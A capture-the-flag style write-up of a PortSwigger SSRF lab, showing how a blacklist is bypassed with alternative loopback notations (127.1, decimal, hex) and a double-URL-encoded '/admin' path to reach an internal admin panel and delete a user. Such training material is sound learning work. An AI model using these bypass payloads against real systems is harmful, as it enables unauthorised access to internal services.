---
title: "SSRF with Blacklist-Based Filtering | PortSwigger"
description: >-
  SSRF with Blacklist-Based Filtering notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: server
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# SSRF with Blacklist-Based Filtering

### SSRF with Blacklist-based Input Filter

{% embed URL="https://portswigger.net/web-security/SSRF/lab-SSRF-with-blacklist-filter" %}

The lab offers a stock verification function that allows recovery of data from an internal system. /
The objective is to access the administration interface on `HTTP://localhost/admin` and delete the user **carlos**. /
Two blacklist-based weak defence mechanisms must be bypassed.

#### Analysis and Circumvention

When replacing the `stockApi` parameter to point directly to the local admin, the query is refused:

```
stockApi=https://localhost/admin
```

<figure><img src="../../.gitbook/assets/image (327).png" alt=""><figcaption></figcaption></figure>

To bypass the blacklist on `localhost`, several variants of internal addresses are tested:

* `https://127.0.0.1`
* `https://127.13.55.222`
* `https://127.0.1`

These attempts also fail.

We then try **hexadecimal** or **decimal** representations of the address:

* `https://0x7F.0x0.0x1`
* `https://2130706433`

Detection always blocks the `/admin` path, which indicates that the defense primarily targets this specific string.

<figure><img src="../../.gitbook/assets/image (328).png" alt=""><figcaption></figcaption></figure>

```javascript
stockApi=http://127.1/%2561dmin
stockApi=http://127.1/%2561dmin/delete?username=carlos
```
